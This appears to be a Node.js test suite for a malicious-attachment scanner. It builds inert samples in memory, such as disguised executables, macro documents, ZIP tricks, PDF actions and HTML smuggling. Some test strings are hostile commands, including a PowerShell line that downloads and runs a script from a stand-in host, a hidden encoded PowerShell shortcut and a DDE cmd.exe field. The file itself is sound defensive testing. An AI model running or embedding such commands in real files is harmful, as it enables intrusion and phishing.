// Pruebas del revisor de archivos. Los archivos de muestra se fabrican aquí,
// en memoria: no hay ningún binario en el repositorio.
// Ejecutar: node --test pruebas/*.test.js
"use strict";
const test = require("node:test");
const assert = require("node:assert/strict");
const zlib = require("node:zlib");
require("../extension/correo/datos.js");
require("../extension/correo/motor.js");
require("../extension/correo/archivo.js");
require("../extension/textos.js");
const A = globalThis.CentinelaArchivo;
const X = globalThis.CentinelaTextos;

const ids = (r) => r.hallazgos.map((h) => h.id);
const revisar = (datos, nombre, opciones) => A.analizarArchivo(new Uint8Array(Buffer.isBuffer(datos) ? datos : Buffer.from(datos, "latin1")), nombre, opciones);
const utf16 = (s) => Buffer.from(s, "utf16le");

// ZIP mínimo: [nombre, contenido, { guardar, cifrado, tam }].
function zip(archivos, { prefijo = Buffer.alloc(0) } = {}) {
  const locales = [], centrales = [];
  let o = 0;
  for (const [nombre, contenido, op = {}] of archivos) {
    const n = Buffer.from(nombre, "utf8"), crudo = Buffer.from(contenido);
    const comp = op.guardar ? crudo : zlib.deflateRawSync(crudo);
    const banderas = 0x800 | (op.cifrado ? 1 : 0), metodo = op.guardar ? 0 : 8;
    const local = Buffer.alloc(30);
    local.writeUInt32LE(0x04034b50, 0); local.writeUInt16LE(20, 4); local.writeUInt16LE(banderas, 6); local.writeUInt16LE(metodo, 8);
    local.writeUInt32LE(comp.length, 18); local.writeUInt32LE(crudo.length, 22); local.writeUInt16LE(n.length, 26);
    const central = Buffer.alloc(46);
    central.writeUInt32LE(0x02014b50, 0); central.writeUInt16LE(20, 4); central.writeUInt16LE(20, 6); central.writeUInt16LE(banderas, 8);
    central.writeUInt16LE(metodo, 10); central.writeUInt32LE(comp.length, 20); central.writeUInt32LE(op.tam ?? crudo.length, 24);
    central.writeUInt16LE(n.length, 28); central.writeUInt32LE(o, 42);
    locales.push(local, n, comp);
    centrales.push(central, n);
    o += 30 + n.length + comp.length;
  }
  const dir = Buffer.concat(centrales), fin = Buffer.alloc(22);
  fin.writeUInt32LE(0x06054b50, 0); fin.writeUInt16LE(archivos.length, 8); fin.writeUInt16LE(archivos.length, 10);
  fin.writeUInt32LE(dir.length, 12); fin.writeUInt32LE(o, 16);
  return Buffer.concat([prefijo, ...locales, dir, fin]);
}
const TIPOS = '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>';
const DOC = (cuerpo = "<w:p><w:r><w:t>Hola</w:t></w:r></w:p>") => `<?xml version="1.0"?><w:document><w:body>${cuerpo}</w:body></w:document>`;
const docx = (extra = [], cuerpo) => zip([["[Content_Types].xml", TIPOS], ["word/document.xml", DOC(cuerpo)], ...extra]);
const rels = (...r) => `<?xml version="1.0"?><Relationships>${r.map(([tipo, destino], i) =>
  `<Relationship Id="rId${i}" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/${tipo}" Target="${destino}" TargetMode="External"/>`).join("")}</Relationships>`;

function pe({ dll = false, seccion = ".text" } = {}) {
  const b = Buffer.alloc(0x400);
  b.write("MZ", 0, "latin1"); b.writeUInt32LE(0x80, 0x3c); b.write("This program cannot be run in DOS mode", 0x4e, "latin1");
  b.write("PE\0\0", 0x80, "latin1"); b.writeUInt16LE(1, 0x86); b.writeUInt16LE(0xe0, 0x94); b.writeUInt16LE(dll ? 0x2102 : 0x0102, 0x96);
  b.writeUInt16LE(0x10b, 0x98); b.write(seccion, 0x98 + 0xe0, "latin1");
  return b;
}
function ole(...nombres) {
  const cab = Buffer.alloc(0x200);
  Buffer.from([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]).copy(cab);
  const dir = Buffer.alloc(0x400);
  utf16("Root Entry").copy(dir);
  return Buffer.concat([cab, dir, ...nombres.map((n) => Buffer.concat([utf16(n), Buffer.alloc(64)]))]);
}
function lnk(relativa, argumentos) {
  const cab = Buffer.alloc(0x4c);
  Buffer.from([0x4c, 0, 0, 0, 0x01, 0x14, 0x02, 0, 0, 0, 0, 0, 0xc0, 0, 0, 0, 0, 0, 0, 0x46]).copy(cab);
  cab.writeUInt32LE(0x08 | 0x20 | 0x80, 0x14);
  const cadena = (s) => { const n = Buffer.alloc(2); n.writeUInt16LE(s.length); return Buffer.concat([n, utf16(s)]); };
  return Buffer.concat([cab, cadena(relativa), cadena(argumentos)]);
}
const PNG = Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), Buffer.alloc(200, 7)]);
const pdf = (...objetos) => Buffer.concat([Buffer.from("%PDF-1.7\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n", "latin1"),
  ...objetos.map((x) => (Buffer.isBuffer(x) ? x : Buffer.from(x + "\n", "latin1"))), Buffer.from("%%EOF\n", "latin1")]);

test("un programa de Windows disfrazado de PDF es peligroso", async () => {
  const r = await revisar(pe(), "Factura_2026.pdf");
  assert.equal(r.real, "pe");
  assert.equal(r.coincide, false);
  assert.ok(ids(r).includes("archivo-tipo-distinto"));
  assert.ok(!ids(r).includes("archivo-programa"), "no repite el mismo aviso");
  assert.equal(r.nivel, "peligroso");
  const m = X.crear("es").motivo(r.hallazgos[0]);
  assert.match(m.detalle, /termina en \.pdf, pero por dentro es un programa de Windows/);
});

test("un programa con su extensión se avisa como programa, y se ve el empaquetador", async () => {
  const r = await revisar(pe({ seccion: "UPX0" }), "instalador.exe");
  assert.equal(r.coincide, true);
  assert.ok(ids(r).includes("archivo-programa") && ids(r).includes("archivo-empaquetado"));
  assert.ok(!ids(r).includes("adjunto-ejecutable"), "el aviso por nombre sobra si el contenido ya lo dice");
  assert.equal(r.nivel, "peligroso");
  assert.equal((await revisar(pe(), "instalador.exe")).nivel, "sospechoso", "un programa sin más señales pide comprobarlo, no alarma");
  assert.equal((await revisar(pe({ dll: true }), "x.dll")).real, "pe-dll");
  assert.equal((await revisar(pe(), "foto.jpg.exe")).nivel, "peligroso");
  assert.ok(ids(await revisar(pe(), "foto.jpg.exe")).includes("adjunto-doble-extension"));
});

test("ZIP: doble extensión, cifrado, anidado y rutas que se escapan", async () => {
  const r = await revisar(zip([["Factura.pdf.exe", "MZ"], ["leeme.txt", "hola"], ["otro.iso", "x"], ["carpeta/", ""]]), "factura.zip");
  assert.equal(r.real, "zip");
  assert.ok(ids(r).includes("archivo-zip-doble") && ids(r).includes("archivo-zip-anidado"));
  assert.equal(r.nivel, "peligroso");
  assert.equal(r.totalEntradas, 3);
  assert.equal(r.entradas.find((e) => e.nombre === "Factura.pdf.exe").sev, "critica");

  const c = await revisar(zip([["pago.scr", "MZ", { cifrado: true }]]), "documentos.zip");
  assert.ok(ids(c).includes("archivo-zip-cifrado") && ids(c).includes("archivo-zip-ejecutable"));
  assert.notEqual(c.nivel, "sin-alertas");

  const t = await revisar(zip([["../../inicio/arranque.txt", "x"]]), "a.zip");
  assert.ok(ids(t).includes("archivo-zip-ruta"));

  const limpio = await revisar(zip([["fotos/playa.jpg", "x"], ["notas.txt", "y"]]), "vacaciones.zip");
  assert.equal(limpio.nivel, "sin-alertas");
  assert.deepEqual(ids(limpio), []);

  const bomba = await revisar(zip([["a.bin", "x", { tam: 4e9 }]]), "b.zip");
  assert.ok(ids(bomba).includes("archivo-zip-bomba"));
});

test("ZIP con datos antepuestos y ZIP roto no rompen la revisión", async () => {
  const r = await revisar(zip([["nota.pdf.js", "x"]], { prefijo: Buffer.alloc(300, 1) }), "x.zip");
  assert.equal(r.real, "desconocido"); // no empieza por la firma de ZIP
  const z = zip([["a.txt", "hola"], ["b.txt", "adios"]]);
  const roto = await revisar(z.subarray(0, z.length - 30), "roto.zip");
  assert.ok(ids(roto).includes("archivo-zip-danado"));
  const basura = Buffer.concat([Buffer.from("PK\u0003\u0004", "latin1"), Buffer.alloc(5000, 0xff)]);
  assert.ok((await revisar(basura, "x.zip")).nivel);
});

test("Word: macros escondidas, plantilla remota, DDE y enlaces", async () => {
  const vba = Buffer.concat([Buffer.from("Attribute VB_Name\0Document_Open\0", "latin1"), utf16("Shell"), Buffer.from("\0CreateObject", "latin1")]);
  const oculto = await revisar(docx([["word/vbaProject.bin", vba]]), "informe.docx");
  assert.equal(oculto.real, "docx");
  assert.ok(ids(oculto).includes("archivo-macros-ocultas"));
  assert.equal(oculto.nivel, "peligroso");
  const declarado = await revisar(docx([["word/vbaProject.bin", vba]]), "informe.docm");
  assert.equal(declarado.hallazgos.find((h) => h.id === "archivo-macros").sev, "alta");
  const manso = await revisar(docx([["word/vbaProject.bin", "Sub Sumar()"]]), "plantilla.docm");
  assert.equal(manso.hallazgos.find((h) => h.id === "archivo-macros").sev, "media");

  const plantilla = await revisar(docx([["word/_rels/settings.xml.rels", rels(["attachedTemplate", "https://ejemplo-malo.top/p.dotm"])]]), "cv.docx");
  assert.ok(ids(plantilla).includes("archivo-plantilla-remota"));
  assert.match(plantilla.hallazgos.find((h) => h.id === "archivo-plantilla-remota").datos.destino, /ejemplo-malo\.top/);

  const objeto = await revisar(docx([["word/_rels/document.xml.rels", rels(["oleObject", "mhtml:https://x.example/a.html!x-usc:https://x.example/a.html"])]]), "a.docx");
  assert.equal(objeto.hallazgos.find((h) => h.id === "archivo-objeto-externo").sev, "alta");

  const dde = await revisar(docx([], '<w:p><w:r><w:instrText>DD</w:instrText></w:r><w:r><w:instrText>EAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc"</w:instrText></w:r></w:p>'), "a.docx");
  assert.ok(ids(dde).includes("archivo-dde"));

  const enlace = await revisar(docx([["word/_rels/document.xml.rels", rels(["hyperlink", "https://paypa1-seguridad.com/entrar"], ["hyperlink", "https://www.wikipedia.org/"])]]), "aviso.docx");
  const h = enlace.hallazgos.find((x) => x.id === "archivo-enlace");
  assert.ok(h, ids(enlace).join());
  assert.equal(h.datos.host, "paypa1-seguridad.com");
  assert.match(X.crear("es").motivo(h).detalle, /^paypa1-seguridad\.com: Imita a PayPal/);
  assert.match(X.crear("en").motivo(h).detalle, /^paypa1-seguridad\.com: Imitates PayPal/);
  assert.equal(enlace.enlaces.length, 2);

  const limpio = await revisar(docx(), "carta.docx");
  assert.equal(limpio.nivel, "sin-alertas");
  assert.equal(limpio.coincide, true);
  const xlm = await revisar(zip([["[Content_Types].xml", TIPOS], ["xl/workbook.xml", "<x/>"], ["xl/macrosheets/sheet1.xml", "<x/>"]]), "a.xlsx");
  assert.ok(ids(xlm).includes("archivo-macros-xlm"));
});

test("Office antiguo: macros que se lanzan solas, paquetes y cifrado", async () => {
  const r = await revisar(Buffer.concat([ole("_VBA_PROJECT", "WordDocument"), Buffer.from("AutoOpen\0WScript.Shell", "latin1")]), "pedido.doc");
  assert.equal(r.real, "ole");
  assert.equal(r.hallazgos.find((h) => h.id === "archivo-ole-macros").sev, "alta");
  const suave = await revisar(ole("_VBA_PROJECT", "Workbook"), "cuentas.xls");
  assert.equal(suave.hallazgos.find((h) => h.id === "archivo-ole-macros").sev, "media");
  assert.ok(ids(await revisar(ole("\u0001Ole10Native"), "a.doc")).includes("archivo-ole-paquete"));
  assert.ok(ids(await revisar(ole("Equation Native"), "a.doc")).includes("archivo-ole-ecuacion"));
  const cifrado = await revisar(ole("EncryptedPackage", "EncryptionInfo"), "nominas.xlsx");
  assert.ok(ids(cifrado).includes("archivo-cifrado"));
  assert.equal(cifrado.coincide, true);
  assert.equal((await revisar(ole("WordDocument"), "carta.doc")).nivel, "sin-alertas");
});

test("PDF: código, acciones, nombres disfrazados y enlaces, también comprimidos", async () => {
  const js = await revisar(pdf("3 0 obj\n<< /OpenAction << /S /JavaScript /JS (app.alert\\(1\\)) >> >>\nendobj"), "aviso.pdf");
  assert.ok(ids(js).includes("archivo-pdf-script") && ids(js).includes("archivo-pdf-accion"));
  assert.equal(js.nivel, "peligroso");

  const ofu = await revisar(pdf("3 0 obj\n<< /S /J#61vaScript /J#53 (x) >>\nendobj"), "a.pdf");
  assert.ok(ids(ofu).includes("archivo-pdf-ofuscado") && ids(ofu).includes("archivo-pdf-script"));

  const fuente = await revisar(pdf("3 0 obj\n<< /Type /Font /BaseFont /Times#20New#20Roman /OpenAction [3 0 R /Fit] >>\nendobj"), "carta.pdf");
  assert.deepEqual(ids(fuente), [], "un nombre de fuente con #20 y una vista inicial no son motivo");
  assert.equal(fuente.nivel, "sin-alertas");

  const uri = await revisar(pdf("4 0 obj\n<< /Type /Annot /A << /S /URI /URI (https://paypa1-seguridad.com/entrar\\)x) >> >>\nendobj"), "factura.pdf");
  assert.ok(ids(uri).includes("archivo-enlace"), ids(uri).join());

  const dentro = zlib.deflateSync(Buffer.from("7 0 << /Type /Annot /A << /S /URI /URI (https://rnicrosoft.com/login) >> >>", "latin1"));
  const comprimido = await revisar(pdf(Buffer.concat([
    Buffer.from(`5 0 obj\n<< /Type /ObjStm /N 1 /First 4 /Length ${dentro.length} /Filter /FlateDecode >>\nstream\n`, "latin1"), dentro,
    Buffer.from("\nendstream\nendobj\n", "latin1")])), "estado.pdf");
  assert.ok(ids(comprimido).includes("archivo-enlace"), "debe ver el enlace dentro del objeto comprimido");
  assert.equal(comprimido.enlaces[0].destino, "rnicrosoft.com");

  const lanzar = await revisar(pdf("3 0 obj\n<< /S /Launch /F (cmd.exe) >>\nendobj"), "a.pdf");
  assert.ok(ids(lanzar).includes("archivo-pdf-lanzar"));
  const incrustado = await revisar(pdf("3 0 obj\n<< /Type /Filespec /F (pago.pdf.exe) /EF << /F 9 0 R >> >>\n9 0 obj << /Type /EmbeddedFile >>\nendobj"), "a.pdf");
  assert.equal(incrustado.hallazgos.find((h) => h.id === "archivo-pdf-incrustado").sev, "alta");
  const xml = await revisar(pdf("3 0 obj\n<< /Type /Filespec /F (factura.xml) >>\n9 0 obj << /Type /EmbeddedFile >>\nendobj"), "a.pdf");
  assert.equal(xml.hallazgos.find((h) => h.id === "archivo-pdf-incrustado").sev, "baja");
  assert.equal(xml.nivel, "sin-alertas");
});

test("páginas web adjuntas: contraseña, saltos, contrabando y código escondido", async () => {
  const clave = await revisar('<!DOCTYPE html><html><body><h1>Microsoft</h1><form action="https://formulario-x.top/a"><input type="password"></form></body></html>', "Factura.html");
  assert.equal(clave.real, "html");
  assert.ok(ids(clave).includes("archivo-html-clave"));
  assert.equal(clave.nivel, "peligroso");
  assert.ok(clave.texto.includes("<form"), "deja ver el texto sin ejecutarlo");

  const comoTexto = await revisar('<html><body><form><input type="password"></form></body></html>', "apuntes.txt");
  assert.deepEqual(ids(comoTexto), [], "con extensión .txt se abre como texto: no es una página");

  const disfraz = await revisar("<html><body><script>location.href='https://x.example/a'</script></body></html>", "escaneo.pdf");
  assert.ok(ids(disfraz).includes("archivo-tipo-distinto") && ids(disfraz).includes("archivo-html-redireccion"));
  assert.equal(disfraz.hallazgos.find((h) => h.id === "archivo-html-redireccion").datos.destino, "x.example");

  const contrabando = await revisar("<html><script>var b=new Blob([atob('TVo=')]);var u=URL.createObjectURL(b);a.download='f.iso';document.write(unescape('%41'))</script></html>", "doc.htm");
  assert.ok(ids(contrabando).includes("archivo-html-contrabando") && ids(contrabando).includes("archivo-html-ofuscado"));

  const svg = await revisar('<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg"><script>top.location="https://x.example"</script></svg>', "logo.svg");
  assert.equal(svg.real, "svg");
  assert.ok(ids(svg).includes("archivo-svg-script"));
  const svgLimpio = await revisar('<svg xmlns="http://www.w3.org/2000/svg"><circle r="4"/></svg>', "logo.svg");
  assert.equal(svgLimpio.nivel, "sin-alertas");
  const simple = await revisar("<!doctype html><html><body><p>Hola</p></body></html>", "nota.html");
  assert.equal(simple.nivel, "sin-alertas");
});

test("RTF con objetos, accesos directos y scripts", async () => {
  const rtf = await revisar("{\\rtf1\\ansi{\\object\\objemb\\objupdate{\\*\\objdata 0105000002000000}}}", "cv.doc");
  assert.equal(rtf.real, "rtf");
  assert.ok(ids(rtf).includes("archivo-rtf-objeto"));
  assert.equal((await revisar("{\\rtf1\\ansi Hola}", "nota.rtf")).nivel, "sin-alertas");

  const acceso = await revisar(lnk("..\\..\\Windows\\System32\\cmd.exe", "/c powershell -w hidden -enc SQBFAFgA"), "Factura.pdf.lnk");
  assert.equal(acceso.real, "lnk");
  const h = acceso.hallazgos.find((x) => x.id === "archivo-lnk");
  assert.equal(h.sev, "critica");
  assert.match(h.datos.orden, /cmd\.exe \/c powershell/);
  assert.equal(acceso.nivel, "peligroso");

  const url = await revisar("[InternetShortcut]\r\nURL=file://192.168.1.9/compartida/pago.exe\r\n", "Pago.url");
  assert.equal(url.real, "url");
  assert.ok(ids(url).includes("archivo-url-local"));

  const ps = await revisar("IEX (New-Object Net.WebClient).DownloadString('https://x.example/a.ps1')", "actualizar.ps1");
  assert.equal(ps.real, "script-ps");
  const hs = ps.hallazgos.find((x) => x.id === "archivo-script");
  assert.match(hs.datos.pistas, /Invoke-Expression, DownloadString/);
  assert.match(X.crear("es").motivo(hs).detalle, /Es un script de PowerShell y contiene órdenes como: Invoke-Expression/);
  const sh = await revisar("#!/bin/sh\necho hola\n", "instalar");
  assert.equal(sh.real, "script-sh");
  assert.match(X.crear("en").motivo(sh.hallazgos.find((x) => x.id === "archivo-script")).detalle, /It is a shell script: opening it/);
});

test("imágenes, discos, archivos vacíos, enormes y el archivo de prueba EICAR", async () => {
  assert.equal((await revisar(PNG, "foto.png")).nivel, "sin-alertas");
  assert.deepEqual(ids(await revisar(PNG, "foto.jpg")), [], "una imagen con otra extensión de imagen no es motivo");
  const poliglota = await revisar(Buffer.concat([PNG, pe()]), "foto.png");
  assert.ok(ids(poliglota).includes("archivo-programa-dentro"));
  const iso = Buffer.alloc(0x8800); iso.write("CD001", 0x8001, "latin1");
  const disco = await revisar(iso, "Documentos.iso");
  assert.equal(disco.real, "iso");
  assert.ok(ids(disco).includes("archivo-disco"));
  assert.deepEqual(ids(await revisar(Buffer.alloc(0), "nada.pdf")), ["archivo-vacio"]);
  const enorme = await revisar(pe(), "juego.exe", { tam: 3e9 });
  assert.ok(enorme.parcial && ids(enorme).includes("archivo-grande") && ids(enorme).includes("archivo-programa"));
  const eicar = await revisar("X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + "EICAR-STANDARD-ANTIVIRUS-TEST-FILE" + "!$H+H*", "eicar.com");
  assert.ok(ids(eicar).includes("archivo-eicar"));
  const raro = await revisar(Buffer.from([1, 2, 3, 0, 0, 9, 200, 201]), "datos.xyz");
  assert.deepEqual(ids(raro), ["archivo-desconocido"]);
  assert.equal(raro.nivel, "sin-alertas");
});

test("ningún archivo raro tumba el revisor y todo motivo sale con su frase", async () => {
  const muestras = [
    [Buffer.from("%PDF-1.4\n/ObjStm stream\n\x00\x01\x02", "latin1"), "a.pdf"], [Buffer.from("PK\u0005\u0006", "latin1"), "a.zip"],
    [Buffer.concat([Buffer.from([0x4c, 0, 0, 0, 0x01, 0x14, 0x02, 0, 0, 0, 0, 0, 0xc0, 0, 0, 0, 0, 0, 0, 0x46]), Buffer.alloc(8, 0xff)]), "a.lnk"],
    [Buffer.from("MZ"), "a.exe"], [Buffer.from([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]), "a.doc"], [Buffer.from("{\\rtf"), "a.rtf"],
    [Buffer.from("\ufeff<html>", "utf16le"), "a.html"], [zip([["[Content_Types].xml", "x"], ["word/vbaProject.bin", "x", { cifrado: true }]]), "a.docm"],
    [pe(), "foto.png"], [zip([["a.pdf.exe", "x"]]), "a.pdf"], ["<svg><script/></svg>", "a.png"], [lnk("calc.exe", ""), "x.lnk"],
  ];
  for (const idioma of X.IDIOMAS) {
    const L = X.crear(idioma);
    for (const [datos, nombre] of muestras) {
      const r = await revisar(datos, nombre);
      assert.ok(["sin-alertas", "precaucion", "sospechoso", "peligroso"].includes(r.nivel), nombre);
      assert.ok(L.real(r.real) && !/desconocido|unknown/.test(L.real("pdf")));
      for (const h of r.hallazgos) {
        const m = L.motivo(h);
        assert.ok(m.titulo && m.titulo !== h.id && m.detalle, `${idioma} ${nombre} ${h.id}`);
        assert.ok(!/[{}]|undefined|\[object/.test(m.titulo + m.detalle), `${idioma} ${nombre} ${h.id}: ${m.detalle}`);
      }
    }
  }
});
